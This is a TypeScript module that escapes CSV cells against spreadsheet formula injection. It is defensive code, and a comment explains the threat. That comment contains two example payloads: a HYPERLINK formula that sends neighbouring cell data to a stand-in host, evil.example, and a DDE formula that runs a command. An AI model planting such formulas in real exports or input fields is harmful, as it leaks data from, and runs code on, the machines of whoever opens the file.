/**
 * CSV generation, with the spreadsheet formula-injection hole closed.
 *
 * THE ATTACK. A CSV is not a data format when a human opens it — it is a program.
 * Excel, LibreOffice and Google Sheets all evaluate a cell beginning with `=`, `+`,
 * `-`, `@`, or a leading tab/carriage return. So a user who names themselves
 *
 *     =HYPERLINK("https://evil.example/?"&A1&A2,"Click for your bonus")
 *
 * has written code that runs on the finance laptop that exports the redemption
 * queue, with that row's neighbouring cells as its payload. `=cmd|'/c calc'!A1` is
 * the same trick reaching further. The export is the delivery mechanism; the
 * attacker never touches the machine.
 *
 * THE FIX is to prefix any such cell with a single quote, which every major
 * spreadsheet treats as "this is text" and strips on display. Quoting alone is NOT
 * enough — `"=1+1"` still evaluates — which is the part that makes this worth its
 * own module with its own tests rather than a `join(',')` at a call site.
 *
 * Flagged in the security review; this is the implementation.
 */

/** Characters that make a spreadsheet treat a cell as a formula. */
const FORMULA_LEAD = /^[=+\-@\t\r]/;

/**
 * One cell, escaped for both CSV and the spreadsheet that will open it.
 *
 * Order matters: neutralise the formula first, then quote. Doing it the other way
 * round puts the apostrophe inside the quotes where it is displayed literally.
 */
export function csvCell(value: unknown): string {
  if (value === null || value === undefined) return '';

  /**
   * An object reaching here would become "[object Object]" — a cell that looks like
   * data and carries none, in a file somebody will reconcile against. JSON is not a
   * great CSV cell either, but it is recoverable and it is obviously wrong at a
   * glance, which "[object Object]" is not.
   */
  let text: string;
  if (value instanceof Date) {
    text = value.toISOString();
  } else if (typeof value === 'object') {
    text = JSON.stringify(value);
  } else {
    // eslint-disable-next-line @typescript-eslint/no-base-to-string -- primitives only by now
    text = String(value);
  }

  // A negative number is a legitimate value, not a formula. Excluding it here keeps
  // the ledger's own deltas readable rather than turning -25 into '-25.
  const isNegativeNumber = typeof value === 'number' && value < 0;
  if (FORMULA_LEAD.test(text) && !isNegativeNumber) {
    text = `'${text}`;
  }

  // RFC 4180: double the quotes, and wrap anything containing a delimiter, a quote
  // or a newline. Wrapping unconditionally would be simpler and would also work,
  // but it makes the file harder to read in a terminal, which is where most of
  // these are first opened.
  if (/[",\n\r]/.test(text)) {
    return `"${text.replaceAll('"', '""')}"`;
  }
  return text;
}

export function csvRow(cells: readonly unknown[]): string {
  return cells.map(csvCell).join(',');
}

/**
 * A complete document.
 *
 * CRLF because RFC 4180 says so and because Excel on Windows — where these are
 * opened — mis-renders a lone LF in a quoted field. The UTF-8 BOM is deliberate for
 * the same audience: without it, Excel reads the file as the system codepage and
 * every Persian name in the export becomes mojibake.
 */
export function csvDocument(header: readonly string[], rows: readonly (readonly unknown[])[]): string {
  const lines = [csvRow(header), ...rows.map(csvRow)];
  return `﻿${lines.join('\r\n')}\r\n`;
}
